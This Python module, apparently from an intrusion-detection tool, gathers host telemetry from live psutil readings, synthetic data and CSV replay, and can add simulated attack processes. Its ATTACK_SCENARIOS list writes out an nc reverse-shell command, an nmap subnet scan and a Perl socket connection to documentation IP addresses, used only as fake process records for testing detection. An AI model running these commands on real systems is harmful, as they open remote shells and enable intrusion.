"""Telemetry collectors for KIDS: Live Host (psutil), Simulation, and CSV Replay."""

from __future__ import annotations

import contextlib
import os
import random
import time
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

import numpy as np
import pandas as pd
import psutil

BENIGN_PROCESS_NAMES = [
    "systemd",
    "kworker",
    "sshd",
    "nginx",
    "python3",
    "bash",
    "mysqld",
    "crond",
    "rsyslog",
    "dockerd",
    "apache2",
    "curl",
]

ATTACK_SCENARIOS = [
    {
        "process": "nc",
        "parent": "nginx",
        "user": "www-data",
        "cmdline": "nc -e /bin/sh 198.51.100.42 4444",
    },
    {
        "process": "nmap",
        "parent": "bash",
        "user": "root",
        "cmdline": "nmap -sS -p- 10.0.0.0/24",
    },
    {
        "process": "perl",
        "parent": "apache2",
        "user": "root",
        "cmdline": "perl -MIO::Socket -e '$s=IO::Socket::INET->new(\"198.51.100.10:9001\");'",
    },
]


def clamp(value: float, low: float = 0.0, high: float = 100.0) -> float:
    """Clamp numeric value into [low, high]."""
    return float(max(low, min(high, value)))


def format_duration(seconds: float) -> str:
    """Format elapsed seconds as DDd HH:MM:SS or HH:MM:SS."""
    total = max(0, int(seconds))
    days, rem = divmod(total, 86400)
    hours, rem = divmod(rem, 3600)
    minutes, secs = divmod(rem, 60)
    if days > 0:
        return f"{days}d {hours:02d}:{minutes:02d}:{secs:02d}"
    return f"{hours:02d}:{minutes:02d}:{secs:02d}"


def _inject_attack_overlay(
    metrics: dict[str, Any],
    tick: int,
    rng: np.random.Generator,
    py_rng: random.Random,
    *,
    replace_base_metrics: bool,
) -> dict[str, Any]:
    """Inject realistic burst spikes and suspicious processes for Attack Simulation Mode."""
    phase = (tick % 20) / 20.0
    spike = float(abs(np.sin(phase * np.pi)) * 55.0)

    if replace_base_metrics:
        cpu = clamp(float(rng.normal(55, 8)) + spike, 0.0, 100.0)
        memory = clamp(float(rng.normal(70, 6)) + spike * 0.55, 0.0, 100.0)
        net_rx = max(0.0, float(rng.normal(420, 50)) + spike * 14.0)
        net_tx = max(0.0, float(rng.normal(240, 35)) + spike * 10.0)
        disk = clamp(float(rng.normal(78, 8)) + spike * 0.4, 0.0, 100.0)
        proc_count = max(1, int(rng.normal(125, 10) + spike * 0.4))
    else:
        cpu = clamp(metrics["cpu"] + 30.0 + spike * 0.65, 0.0, 100.0)
        memory = clamp(metrics["memory"] + 8.0 + spike * 0.15, 0.0, 100.0)
        net_rx = max(0.0, metrics["net_rx"] + 380.0 + spike * 12.0)
        net_tx = max(0.0, metrics["net_tx"] + 250.0 + spike * 8.0)
        disk = clamp(metrics["disk"] + spike * 0.25, 0.0, 100.0)
        proc_count = metrics["proc_count"] + 2

    injected_procs = []
    for scenario in py_rng.sample(ATTACK_SCENARIOS, k=2):
        injected_procs.append({
            "process": scenario["process"],
            "pid": py_rng.randint(10000, 59999),
            "ppid": py_rng.randint(100, 999),
            "parent": scenario["parent"],
            "cpu_%": round(py_rng.uniform(22.0, 82.0), 2),
            "mem_%": round(py_rng.uniform(4.0, 22.0), 2),
            "status": "⚠ SIMULATED",
            "user": scenario["user"],
            "cmdline": scenario["cmdline"],
            "simulated": True,
        })

    combined = injected_procs + list(metrics["processes"])
    metrics["cpu"] = round(cpu, 2)
    metrics["memory"] = round(memory, 2)
    metrics["net_rx"] = round(net_rx, 2)
    metrics["net_tx"] = round(net_tx, 2)
    metrics["disk"] = round(disk, 2)
    metrics["proc_count"] = proc_count
    metrics["processes"] = combined[:12]
    metrics["attack_simulated"] = True
    return metrics


class LiveHostCollector:
    """Collects real host telemetry using psutil with cross-platform fallbacks."""

    def __init__(self, top_processes: int = 10, seed: int = 42) -> None:
        self.top_processes = top_processes
        self._rng = np.random.default_rng(seed)
        self._py_rng = random.Random(seed)
        self._last_time = time.monotonic()
        self._last_net = self._safe_net_counters()
        self._last_disk_io = self._safe_disk_io_counters()
        self._disk_io_available = self._last_disk_io is not None
        self._proc_cache: dict[int, psutil.Process] = {}
        self._self_proc = psutil.Process(os.getpid())
        self._boot_time = self._safe_boot_time()
        # Prime CPU counters so subsequent calls reflect real intervals
        with contextlib.suppress(psutil.Error, OSError):
            psutil.cpu_percent(interval=None)
            self._self_proc.cpu_percent(interval=None)

    @staticmethod
    def _safe_net_counters():
        try:
            return psutil.net_io_counters()
        except (psutil.Error, OSError, RuntimeError):
            return None

    @staticmethod
    def _safe_disk_io_counters():
        try:
            return psutil.disk_io_counters()
        except (psutil.Error, OSError, RuntimeError):
            return None

    @staticmethod
    def _safe_boot_time() -> float:
        try:
            return float(psutil.boot_time())
        except (psutil.Error, OSError, RuntimeError):
            return time.time()

    def _collect_processes(self) -> tuple[int, list[dict[str, Any]]]:
        """Collect active process snapshot and resolve parent names."""
        raw: list[dict[str, Any]] = []
        name_by_pid: dict[int, str] = {}
        seen_pids: set[int] = set()

        for proc in psutil.process_iter(["pid", "ppid", "name", "username"]):
            try:
                info = proc.info
                pid = int(info["pid"])
                seen_pids.add(pid)
                name = info.get("name") or f"pid-{pid}"
                name_by_pid[pid] = name

                cached = self._proc_cache.get(pid)
                if cached is None:
                    self._proc_cache[pid] = proc
                    cached = proc

                cpu_pct = cached.cpu_percent(interval=None)
                mem_pct = cached.memory_percent()
                try:
                    cmdline_list = cached.cmdline() or []
                    cmdline = " ".join(cmdline_list)[:240]
                except (psutil.AccessDenied, psutil.NoSuchProcess, psutil.ZombieProcess):
                    cmdline = ""

                raw.append({
                    "process": name,
                    "pid": pid,
                    "ppid": int(info.get("ppid") or 0),
                    "cpu_%": round(clamp(float(cpu_pct or 0.0), 0.0, 100.0), 2),
                    "mem_%": round(clamp(float(mem_pct or 0.0), 0.0, 100.0), 2),
                    "status": "running",
                    "user": info.get("username") or "unknown",
                    "cmdline": cmdline,
                    "simulated": False,
                })
            except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess, OSError):
                continue

        # Prune exited processes from cache to prevent unbounded growth
        for stale_pid in list(self._proc_cache):
            if stale_pid not in seen_pids:
                del self._proc_cache[stale_pid]

        for entry in raw:
            entry["parent"] = name_by_pid.get(entry["ppid"], "unknown")

        raw.sort(key=lambda p: (p["cpu_%"], p["mem_%"]), reverse=True)
        return len(raw), raw[: self.top_processes]

    def collect(self, attack_mode: bool = False, tick: int = 0) -> dict[str, Any]:
        """Collect one snapshot of real host metrics."""
        now_dt = datetime.now(UTC).astimezone()
        now_mono = time.monotonic()
        elapsed = max(0.2, now_mono - self._last_time)
        self._last_time = now_mono

        cpu = clamp(float(psutil.cpu_percent(interval=None)), 0.0, 100.0)
        memory = clamp(float(psutil.virtual_memory().percent), 0.0, 100.0)
        disk_usage_pct = clamp(float(psutil.disk_usage("/").percent), 0.0, 100.0)

        net_now = self._safe_net_counters()
        net_rx_kbs = 0.0
        net_tx_kbs = 0.0
        if net_now is not None and self._last_net is not None:
            rx_delta = max(0, net_now.bytes_recv - self._last_net.bytes_recv)
            tx_delta = max(0, net_now.bytes_sent - self._last_net.bytes_sent)
            net_rx_kbs = rx_delta / 1024.0 / elapsed
            net_tx_kbs = tx_delta / 1024.0 / elapsed
        self._last_net = net_now

        disk_read_mbs: float | None = None
        disk_write_mbs: float | None = None
        if self._disk_io_available:
            disk_now = self._safe_disk_io_counters()
            if disk_now is not None and self._last_disk_io is not None:
                read_delta = max(0, disk_now.read_bytes - self._last_disk_io.read_bytes)
                write_delta = max(0, disk_now.write_bytes - self._last_disk_io.write_bytes)
                disk_read_mbs = round(read_delta / (1024.0 * 1024.0) / elapsed, 3)
                disk_write_mbs = round(write_delta / (1024.0 * 1024.0) / elapsed, 3)
            else:
                self._disk_io_available = False
            self._last_disk_io = disk_now

        proc_count, processes = self._collect_processes()

        # Measure monitor process overhead
        try:
            overhead_cpu = round(float(self._self_proc.cpu_percent(interval=None)), 2)
            overhead_mem_mb = round(self._self_proc.memory_info().rss / (1024.0 * 1024.0), 1)
        except (psutil.Error, OSError):
            overhead_cpu = 0.0
            overhead_mem_mb = 0.0

        metrics: dict[str, Any] = {
            "timestamp": now_dt,
            "source_mode": "Live Host (psutil)",
            "cpu": round(cpu, 2),
            "memory": round(memory, 2),
            "net_rx": round(net_rx_kbs, 2),
            "net_tx": round(net_tx_kbs, 2),
            "disk": round(disk_usage_pct, 2),
            "disk_read_mb_s": disk_read_mbs,
            "disk_write_mb_s": disk_write_mbs,
            "disk_io_available": self._disk_io_available,
            "proc_count": proc_count,
            "processes": processes,
            "uptime": format_duration(time.time() - self._boot_time),
            "overhead_cpu_%": overhead_cpu,
            "overhead_mem_mb": overhead_mem_mb,
            "attack_simulated": False,
        }

        if attack_mode:
            metrics = _inject_attack_overlay(
                metrics,
                tick=tick,
                rng=self._rng,
                py_rng=self._py_rng,
                replace_base_metrics=False,
            )

        return metrics


class SimulationCollector:
    """Synthetic telemetry generator with strictly separated benign and attack pools."""

    def __init__(self, seed: int | None = None, top_processes: int = 8) -> None:
        self._rng = np.random.default_rng(seed)
        self._py_rng = random.Random(seed)
        self._started_at = time.monotonic()
        self.top_processes = top_processes

    def collect(self, attack_mode: bool = False, tick: int = 0) -> dict[str, Any]:
        """Generate one synthetic telemetry snapshot with valid bounded units."""
        now_dt = datetime.now(UTC).astimezone()
        cpu = clamp(float(self._rng.normal(35, 8)), 0.0, 100.0)
        memory = clamp(float(self._rng.normal(55, 5)), 0.0, 100.0)
        net_rx = max(0.0, float(self._rng.normal(150, 30)))
        net_tx = max(0.0, float(self._rng.normal(80, 20)))
        disk = clamp(float(self._rng.normal(40, 8)), 0.0, 100.0)
        proc_count = max(1, int(self._rng.normal(95, 5)))

        k = min(self.top_processes, len(BENIGN_PROCESS_NAMES))
        processes = []
        for proc_name in self._py_rng.sample(BENIGN_PROCESS_NAMES, k=k):
            processes.append({
                "process": proc_name,
                "pid": self._py_rng.randint(1000, 9999),
                "ppid": 1,
                "parent": "systemd",
                "cpu_%": round(self._py_rng.uniform(0.1, 14.0), 2),
                "mem_%": round(self._py_rng.uniform(0.2, 7.5), 2),
                "status": "running",
                "user": self._py_rng.choice(["www-data", "daemon", "nobody", "ubuntu"]),
                "cmdline": f"/usr/bin/{proc_name} --daemon",
                "simulated": True,
            })

        metrics: dict[str, Any] = {
            "timestamp": now_dt,
            "source_mode": "Simulated / Demo",
            "cpu": round(cpu, 2),
            "memory": round(memory, 2),
            "net_rx": round(net_rx, 2),
            "net_tx": round(net_tx, 2),
            "disk": round(disk, 2),
            "disk_read_mb_s": round(max(0.0, float(self._rng.normal(12.0, 3.0))), 3),
            "disk_write_mb_s": round(max(0.0, float(self._rng.normal(8.0, 2.5))), 3),
            "disk_io_available": True,
            "proc_count": proc_count,
            "processes": processes,
            "uptime": format_duration(time.monotonic() - self._started_at),
            "overhead_cpu_%": 0.0,
            "overhead_mem_mb": 0.0,
            "attack_simulated": False,
        }

        if attack_mode:
            metrics = _inject_attack_overlay(
                metrics,
                tick=tick,
                rng=self._rng,
                py_rng=self._py_rng,
                replace_base_metrics=True,
            )

        return metrics


class CSVReplayCollector:
    """Replays telemetry rows sequentially from a CSV trace (e.g., captured or benchmark CSV)."""

    REQUIRED_COLS = ("cpu", "memory", "net_rx", "net_tx", "disk")

    def __init__(self, dataframe: pd.DataFrame) -> None:
        missing = [c for c in self.REQUIRED_COLS if c not in dataframe.columns]
        if missing:
            raise ValueError(f"CSV replay data missing required columns: {missing}")
        self._df = dataframe.reset_index(drop=True)
        self._cursor = 0
        self._started_at = time.monotonic()
        self._rng = np.random.default_rng(42)
        self._py_rng = random.Random(42)

    @classmethod
    def from_path(cls, path: Path | str) -> CSVReplayCollector:
        return cls(pd.read_csv(path))

    @property
    def total_rows(self) -> int:
        return len(self._df)

    def collect(self, attack_mode: bool = False, tick: int = 0) -> dict[str, Any]:
        if self._df.empty:
            raise ValueError("CSV replay dataframe is empty")
        row = self._df.iloc[self._cursor % len(self._df)]
        self._cursor += 1

        label = int(row["label"]) if "label" in row and pd.notna(row["label"]) else None
        process_name = str(row["process"]) if "process" in row and pd.notna(row["process"]) else "replay-host"
        cmdline = str(row["cmdline"]) if "cmdline" in row and pd.notna(row["cmdline"]) else ""
        parent = str(row["parent"]) if "parent" in row and pd.notna(row["parent"]) else "systemd"

        processes = [{
            "process": process_name,
            "pid": int(row["pid"]) if "pid" in row and pd.notna(row["pid"]) else 1000 + (self._cursor % 500),
            "ppid": 1,
            "parent": parent,
            "cpu_%": round(clamp(float(row["cpu"]), 0.0, 100.0), 2),
            "mem_%": round(clamp(float(row["memory"]), 0.0, 100.0), 2),
            "status": "⚠ LABELED ATTACK" if label == 1 else "running",
            "user": str(row["user"]) if "user" in row and pd.notna(row["user"]) else "ubuntu",
            "cmdline": cmdline,
            "simulated": False,
        }]

        metrics: dict[str, Any] = {
            "timestamp": datetime.now(UTC).astimezone(),
            "source_mode": "CSV Replay",
            "cpu": round(clamp(float(row["cpu"]), 0.0, 100.0), 2),
            "memory": round(clamp(float(row["memory"]), 0.0, 100.0), 2),
            "net_rx": round(max(0.0, float(row["net_rx"])), 2),
            "net_tx": round(max(0.0, float(row["net_tx"])), 2),
            "disk": round(clamp(float(row["disk"]), 0.0, 100.0), 2),
            "disk_read_mb_s": None,
            "disk_write_mb_s": None,
            "disk_io_available": False,
            "proc_count": int(row["proc_count"]) if "proc_count" in row and pd.notna(row["proc_count"]) else 90,
            "processes": processes,
            "uptime": format_duration(time.monotonic() - self._started_at),
            "overhead_cpu_%": 0.0,
            "overhead_mem_mb": 0.0,
            "ground_truth_label": label,
            "replay_row": ((self._cursor - 1) % len(self._df)) + 1,
            "replay_total": len(self._df),
            "attack_simulated": False,
        }

        if attack_mode:
            metrics = _inject_attack_overlay(
                metrics,
                tick=tick,
                rng=self._rng,
                py_rng=self._py_rng,
                replace_base_metrics=False,
            )

        return metrics
